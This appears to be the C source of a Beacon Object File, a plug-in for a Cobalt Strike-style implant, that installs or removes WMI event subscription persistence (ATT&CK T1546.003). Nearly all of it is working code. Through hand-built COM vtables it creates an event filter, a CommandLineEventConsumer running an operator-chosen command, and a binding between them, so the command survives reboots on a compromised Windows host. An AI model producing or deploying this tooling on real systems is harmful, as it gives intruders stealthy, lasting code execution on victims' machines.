/*
 * persistence-wmi BOF
 * -------------------
 * WMI event subscription persistence (MITRE ATT&CK T1546.003).
 *
 * Creates or removes a permanent WMI event subscription that executes
 * a command when a WQL trigger fires.  Subscriptions survive reboots.
 *
 * Arguments:
 *   action  (int)         0 = create, 1 = remove
 *   name    (wchar_t*)    subscription name
 *   query   (wchar_t*)    WQL trigger query  (create only)
 *   command (wchar_t*)    command to execute  (create only)
 */

#include <windows.h>
#include "beacon.h"

/* ------------------------------------------------------------------ */
/*  DFR imports                                                        */
/* ------------------------------------------------------------------ */
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoInitializeEx(LPVOID, DWORD);
DECLSPEC_IMPORT VOID    WINAPI OLE32$CoUninitialize(void);
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoCreateInstance(REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID*);
DECLSPEC_IMPORT BSTR    WINAPI OleAut32$SysAllocString(const OLECHAR*);
DECLSPEC_IMPORT VOID    WINAPI OleAut32$SysFreeString(BSTR);
DECLSPEC_IMPORT VOID    WINAPI OleAut32$VariantInit(VARIANTARG*);
DECLSPEC_IMPORT HRESULT WINAPI OleAut32$VariantClear(VARIANTARG*);
DECLSPEC_IMPORT int     WINAPI MSVCRT$swprintf(wchar_t*, const wchar_t*, ...);
DECLSPEC_IMPORT size_t  WINAPI MSVCRT$wcslen(const wchar_t*);

/* ------------------------------------------------------------------ */
/*  GUIDs                                                              */
/* ------------------------------------------------------------------ */
static const GUID CLSID_WbemLocator =
    { 0x4590f811, 0x1d3a, 0x11d0, { 0x89, 0x1f, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24 } };

static const GUID IID_IWbemLocator =
    { 0xdc12a687, 0x737f, 0x11cf, { 0x88, 0x4d, 0x00, 0xaa, 0x00, 0x4b, 0x2e, 0x24 } };

/* ------------------------------------------------------------------ */
/*  COM vtable structures                                              */
/* ------------------------------------------------------------------ */

/* IWbemLocator ---------------------------------------------------- */
typedef struct {
    /* IUnknown */
    HRESULT (STDMETHODCALLTYPE *QueryInterface)(void*, REFIID, void**);
    ULONG   (STDMETHODCALLTYPE *AddRef)(void*);
    ULONG   (STDMETHODCALLTYPE *Release)(void*);
    /* IWbemLocator */
    HRESULT (STDMETHODCALLTYPE *ConnectServer)(
        void*, BSTR, BSTR, BSTR, BSTR, long, BSTR, void*, void**);
} IWbemLocatorVtbl;

typedef struct { IWbemLocatorVtbl *lpVtbl; } IWbemLocator;

/* IWbemServices --------------------------------------------------- */
/*
 * vtable layout (indices from 0):
 *   0  QueryInterface
 *   1  AddRef
 *   2  Release
 *   3  OpenNamespace
 *   4  CancelAsyncCall
 *   5  QueryObjectSink
 *   6  GetObject            <-- we need this
 *   7  GetObjectAsync
 *   8  PutClass
 *   9  PutClassAsync
 *  10  DeleteClass
 *  11  DeleteClassAsync
 *  12  CreateClassEnum
 *  13  CreateClassEnumAsync
 *  14  PutInstance          <-- we need this
 *  15  PutInstanceAsync
 *  16  DeleteInstance       <-- we need this
 */
typedef struct {
    /* 0  */ HRESULT (STDMETHODCALLTYPE *QueryInterface)(void*, REFIID, void**);
    /* 1  */ ULONG   (STDMETHODCALLTYPE *AddRef)(void*);
    /* 2  */ ULONG   (STDMETHODCALLTYPE *Release)(void*);
    /* 3  */ void    *OpenNamespace;
    /* 4  */ void    *CancelAsyncCall;
    /* 5  */ void    *QueryObjectSink;
    /* 6  */ HRESULT (STDMETHODCALLTYPE *GetObject)(
                 void*, BSTR, long, void*, void**, void**);
    /* 7  */ void    *GetObjectAsync;
    /* 8  */ void    *PutClass;
    /* 9  */ void    *PutClassAsync;
    /* 10 */ void    *DeleteClass;
    /* 11 */ void    *DeleteClassAsync;
    /* 12 */ void    *CreateClassEnum;
    /* 13 */ void    *CreateClassEnumAsync;
    /* 14 */ HRESULT (STDMETHODCALLTYPE *PutInstance)(
                 void*, void*, long, void*, void**);
    /* 15 */ void    *PutInstanceAsync;
    /* 16 */ HRESULT (STDMETHODCALLTYPE *DeleteInstance)(
                 void*, BSTR, long, void*, void**);
} IWbemServicesVtbl;

typedef struct { IWbemServicesVtbl *lpVtbl; } IWbemServices;

/* IWbemClassObject ------------------------------------------------ */
/*
 * vtable layout (indices from 0):
 *   0  QueryInterface
 *   1  AddRef
 *   2  Release
 *   3  GetQualifierSet
 *   4  Get
 *   5  Put
 *   6  Delete
 *   7  GetNames
 *   8  BeginEnumeration
 *   9  Next
 *  10  EndEnumeration
 *  11  GetPropertyQualifierSet
 *  12  Clone
 *  13  GetObjectText
 *  14  SpawnDerivedClass
 *  15  SpawnInstance         <-- we need this
 */
typedef struct {
    /* 0  */ HRESULT (STDMETHODCALLTYPE *QueryInterface)(void*, REFIID, void**);
    /* 1  */ ULONG   (STDMETHODCALLTYPE *AddRef)(void*);
    /* 2  */ ULONG   (STDMETHODCALLTYPE *Release)(void*);
    /* 3  */ void    *GetQualifierSet;
    /* 4  */ HRESULT (STDMETHODCALLTYPE *Get)(
                 void*, LPCWSTR, long, VARIANT*, long*, long*);
    /* 5  */ HRESULT (STDMETHODCALLTYPE *Put)(
                 void*, LPCWSTR, long, VARIANT*, long);
    /* 6  */ void    *Delete;
    /* 7  */ void    *GetNames;
    /* 8  */ void    *BeginEnumeration;
    /* 9  */ void    *Next;
    /* 10 */ void    *EndEnumeration;
    /* 11 */ void    *GetPropertyQualifierSet;
    /* 12 */ void    *Clone;
    /* 13 */ void    *GetObjectText;
    /* 14 */ void    *SpawnDerivedClass;
    /* 15 */ HRESULT (STDMETHODCALLTYPE *SpawnInstance)(void*, long, void**);
} IWbemClassObjectVtbl;

typedef struct { IWbemClassObjectVtbl *lpVtbl; } IWbemClassObject;

/* WBEM flags */
#ifndef WBEM_FLAG_CREATE_OR_UPDATE
#define WBEM_FLAG_CREATE_OR_UPDATE 0x00000000
#endif

/* ------------------------------------------------------------------ */
/*  Helpers                                                            */
/* ------------------------------------------------------------------ */

/* Set a BSTR property on a WMI class object */
static HRESULT put_bstr_prop(IWbemClassObject *obj, LPCWSTR name, const wchar_t *value) {
    VARIANT v;
    OleAut32$VariantInit(&v);
    v.vt      = VT_BSTR;
    v.bstrVal = OleAut32$SysAllocString(value);
    if (!v.bstrVal) return E_OUTOFMEMORY;
    HRESULT hr = obj->lpVtbl->Put(obj, name, 0, &v, 0);
    OleAut32$SysFreeString(v.bstrVal);
    return hr;
}

/* ------------------------------------------------------------------ */
/*  Create subscription                                                */
/* ------------------------------------------------------------------ */
static HRESULT create_subscription(
    IWbemServices *pSvc,
    const wchar_t *name,
    const wchar_t *wqlQuery,
    const wchar_t *command)
{
    HRESULT hr;
    IWbemClassObject *pFilterClass    = NULL;
    IWbemClassObject *pFilterInst     = NULL;
    IWbemClassObject *pConsumerClass  = NULL;
    IWbemClassObject *pConsumerInst   = NULL;
    IWbemClassObject *pBindingClass   = NULL;
    IWbemClassObject *pBindingInst    = NULL;
    BSTR bstrFilterClass   = NULL;
    BSTR bstrConsumerClass = NULL;
    BSTR bstrBindingClass  = NULL;

    /* ---- 1. __EventFilter ---- */
    bstrFilterClass = OleAut32$SysAllocString(L"__EventFilter");
    hr = pSvc->lpVtbl->GetObject(pSvc, bstrFilterClass, 0, NULL,
                                  (void**)&pFilterClass, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetObject __EventFilter failed: 0x%x", hr);
        goto done;
    }

    hr = pFilterClass->lpVtbl->SpawnInstance(pFilterClass, 0, (void**)&pFilterInst);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] SpawnInstance __EventFilter failed: 0x%x", hr);
        goto done;
    }

    hr = put_bstr_prop(pFilterInst, L"Name", name);
    if (FAILED(hr)) goto done;
    hr = put_bstr_prop(pFilterInst, L"QueryLanguage", L"WQL");
    if (FAILED(hr)) goto done;
    hr = put_bstr_prop(pFilterInst, L"Query", wqlQuery);
    if (FAILED(hr)) goto done;
    hr = put_bstr_prop(pFilterInst, L"EventNamespace", L"root\\cimv2");
    if (FAILED(hr)) goto done;

    hr = pSvc->lpVtbl->PutInstance(pSvc, pFilterInst, WBEM_FLAG_CREATE_OR_UPDATE,
                                    NULL, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] PutInstance __EventFilter failed: 0x%x", hr);
        goto done;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] __EventFilter '%S' created", name);

    /* ---- 2. CommandLineEventConsumer ---- */
    bstrConsumerClass = OleAut32$SysAllocString(L"CommandLineEventConsumer");
    hr = pSvc->lpVtbl->GetObject(pSvc, bstrConsumerClass, 0, NULL,
                                  (void**)&pConsumerClass, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetObject CommandLineEventConsumer failed: 0x%x", hr);
        goto done;
    }

    hr = pConsumerClass->lpVtbl->SpawnInstance(pConsumerClass, 0, (void**)&pConsumerInst);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] SpawnInstance CommandLineEventConsumer failed: 0x%x", hr);
        goto done;
    }

    hr = put_bstr_prop(pConsumerInst, L"Name", name);
    if (FAILED(hr)) goto done;
    hr = put_bstr_prop(pConsumerInst, L"CommandLineTemplate", command);
    if (FAILED(hr)) goto done;

    hr = pSvc->lpVtbl->PutInstance(pSvc, pConsumerInst, WBEM_FLAG_CREATE_OR_UPDATE,
                                    NULL, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] PutInstance CommandLineEventConsumer failed: 0x%x", hr);
        goto done;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] CommandLineEventConsumer '%S' created", name);

    /* ---- 3. __FilterToConsumerBinding ---- */
    bstrBindingClass = OleAut32$SysAllocString(L"__FilterToConsumerBinding");
    hr = pSvc->lpVtbl->GetObject(pSvc, bstrBindingClass, 0, NULL,
                                  (void**)&pBindingClass, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] GetObject __FilterToConsumerBinding failed: 0x%x", hr);
        goto done;
    }

    hr = pBindingClass->lpVtbl->SpawnInstance(pBindingClass, 0, (void**)&pBindingInst);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] SpawnInstance __FilterToConsumerBinding failed: 0x%x", hr);
        goto done;
    }

    {
        wchar_t filterPath[512];
        wchar_t consumerPath[512];

        MSVCRT$swprintf(filterPath,
            L"__EventFilter.Name=\"%s\"", name);
        MSVCRT$swprintf(consumerPath,
            L"CommandLineEventConsumer.Name=\"%s\"", name);

        hr = put_bstr_prop(pBindingInst, L"Filter", filterPath);
        if (FAILED(hr)) goto done;
        hr = put_bstr_prop(pBindingInst, L"Consumer", consumerPath);
        if (FAILED(hr)) goto done;
    }

    hr = pSvc->lpVtbl->PutInstance(pSvc, pBindingInst, WBEM_FLAG_CREATE_OR_UPDATE,
                                    NULL, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] PutInstance __FilterToConsumerBinding failed: 0x%x", hr);
        goto done;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] __FilterToConsumerBinding created");
    BeaconPrintf(CALLBACK_OUTPUT, "[+] WMI event subscription '%S' installed successfully", name);

done:
    if (bstrFilterClass)   OleAut32$SysFreeString(bstrFilterClass);
    if (bstrConsumerClass) OleAut32$SysFreeString(bstrConsumerClass);
    if (bstrBindingClass)  OleAut32$SysFreeString(bstrBindingClass);
    if (pFilterClass)      pFilterClass->lpVtbl->Release(pFilterClass);
    if (pFilterInst)       pFilterInst->lpVtbl->Release(pFilterInst);
    if (pConsumerClass)    pConsumerClass->lpVtbl->Release(pConsumerClass);
    if (pConsumerInst)     pConsumerInst->lpVtbl->Release(pConsumerInst);
    if (pBindingClass)     pBindingClass->lpVtbl->Release(pBindingClass);
    if (pBindingInst)      pBindingInst->lpVtbl->Release(pBindingInst);
    return hr;
}

/* ------------------------------------------------------------------ */
/*  Remove subscription                                                */
/* ------------------------------------------------------------------ */
static HRESULT remove_subscription(IWbemServices *pSvc, const wchar_t *name)
{
    HRESULT hr, lastErr = S_OK;
    wchar_t path[512];
    BSTR bstrPath = NULL;

    /* Delete binding first */
    MSVCRT$swprintf(path,
        L"__FilterToConsumerBinding.Filter=\"__EventFilter.Name=\\\"%s\\\"\","
        L"Consumer=\"CommandLineEventConsumer.Name=\\\"%s\\\"\"",
        name, name);
    bstrPath = OleAut32$SysAllocString(path);
    hr = pSvc->lpVtbl->DeleteInstance(pSvc, bstrPath, 0, NULL, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] DeleteInstance binding failed: 0x%x", hr);
        lastErr = hr;
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] __FilterToConsumerBinding removed");
    }
    OleAut32$SysFreeString(bstrPath);

    /* Delete consumer */
    MSVCRT$swprintf(path, L"CommandLineEventConsumer.Name=\"%s\"", name);
    bstrPath = OleAut32$SysAllocString(path);
    hr = pSvc->lpVtbl->DeleteInstance(pSvc, bstrPath, 0, NULL, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] DeleteInstance consumer failed: 0x%x", hr);
        lastErr = hr;
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] CommandLineEventConsumer '%S' removed", name);
    }
    OleAut32$SysFreeString(bstrPath);

    /* Delete filter */
    MSVCRT$swprintf(path, L"__EventFilter.Name=\"%s\"", name);
    bstrPath = OleAut32$SysAllocString(path);
    hr = pSvc->lpVtbl->DeleteInstance(pSvc, bstrPath, 0, NULL, NULL);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] DeleteInstance filter failed: 0x%x", hr);
        lastErr = hr;
    } else {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] __EventFilter '%S' removed", name);
    }
    OleAut32$SysFreeString(bstrPath);

    if (SUCCEEDED(lastErr))
        BeaconPrintf(CALLBACK_OUTPUT, "[+] WMI subscription '%S' fully removed", name);

    return lastErr;
}

/* ------------------------------------------------------------------ */
/*  Entry point                                                        */
/* ------------------------------------------------------------------ */

void go(char *args, int len) {
    datap parser;
    int action;
    wchar_t *name    = NULL;
    wchar_t *query   = NULL;
    wchar_t *command = NULL;
    int nameLen = 0, queryLen = 0, commandLen = 0;

    HRESULT hr;
    BOOL comInit = FALSE;
    IWbemLocator  *pLocator  = NULL;
    IWbemServices *pSvc      = NULL;
    BSTR bstrNamespace       = NULL;

    /* Parse arguments */
    BeaconDataParse(&parser, args, len);
    action  = BeaconDataInt(&parser);
    name    = (wchar_t*)BeaconDataExtract(&parser, &nameLen);
    query   = (wchar_t*)BeaconDataExtract(&parser, &queryLen);
    command = (wchar_t*)BeaconDataExtract(&parser, &commandLen);

    if (!name || nameLen <= 2) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Subscription name is required");
        return;
    }

    if (action == 0) {
        /* create mode */
        if (!query || queryLen <= 2) {
            BeaconPrintf(CALLBACK_ERROR, "[-] WQL trigger query is required for create");
            return;
        }
        if (!command || commandLen <= 2) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Command to execute is required for create");
            return;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Creating WMI subscription '%S'", name);
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Query  : %S", query);
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Command: %S", command);
    } else if (action == 1) {
        BeaconPrintf(CALLBACK_OUTPUT, "[*] Removing WMI subscription '%S'", name);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid action: %d (0=create, 1=remove)", action);
        return;
    }

    /* Initialize COM */
    hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CoInitializeEx failed: 0x%x", hr);
        goto cleanup;
    }
    comInit = TRUE;

    /* Create WbemLocator */
    hr = OLE32$CoCreateInstance(&CLSID_WbemLocator, NULL, CLSCTX_INPROC_SERVER,
                                 &IID_IWbemLocator, (void**)&pLocator);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CoCreateInstance WbemLocator failed: 0x%x", hr);
        goto cleanup;
    }

    /* Connect to root\subscription namespace */
    bstrNamespace = OleAut32$SysAllocString(L"root\\subscription");
    hr = pLocator->lpVtbl->ConnectServer(pLocator, bstrNamespace,
                                          NULL, NULL, NULL, 0, NULL, NULL,
                                          (void**)&pSvc);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] ConnectServer root\\subscription failed: 0x%x", hr);
        goto cleanup;
    }

    /* Dispatch */
    if (action == 0) {
        create_subscription(pSvc, name, query, command);
    } else {
        remove_subscription(pSvc, name);
    }

cleanup:
    if (bstrNamespace) OleAut32$SysFreeString(bstrNamespace);
    if (pSvc)          pSvc->lpVtbl->Release(pSvc);
    if (pLocator)      pLocator->lpVtbl->Release(pLocator);
    if (comInit)       OLE32$CoUninitialize();
}
